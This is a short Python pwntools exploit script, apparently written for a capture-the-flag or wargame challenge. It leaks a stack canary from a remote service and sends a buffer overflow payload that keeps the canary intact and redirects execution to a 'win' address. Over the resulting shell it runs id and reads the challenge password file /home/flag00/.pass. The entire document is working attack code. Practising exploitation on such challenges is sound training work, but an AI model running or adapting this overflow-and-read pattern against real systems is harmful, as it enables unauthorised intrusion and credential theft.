#!/usr/bin/env python3
import sys
from pwn import *
context.clear(arch="amd64", os="linux"); context.log_level="error"
sys.path.insert(0,'.')
import exploit as E
can = E.leak_canary()
print("[+] canary = 0x%016x"%can, flush=True)
r = remote(E.HOST, E.PORT)
r.recvuntil(E.PROMPT, timeout=3)
r.send(b"A"*E.PAD + p64(can) + p64(0) + p64(E.WIN))
r.recvuntil(b"Input received", timeout=3)
r.sendline(b"echo ===PWNED===; id; cat /home/flag00/.pass; echo ===DONE===")
print(r.recvall(timeout=6).decode(errors="replace"), flush=True)
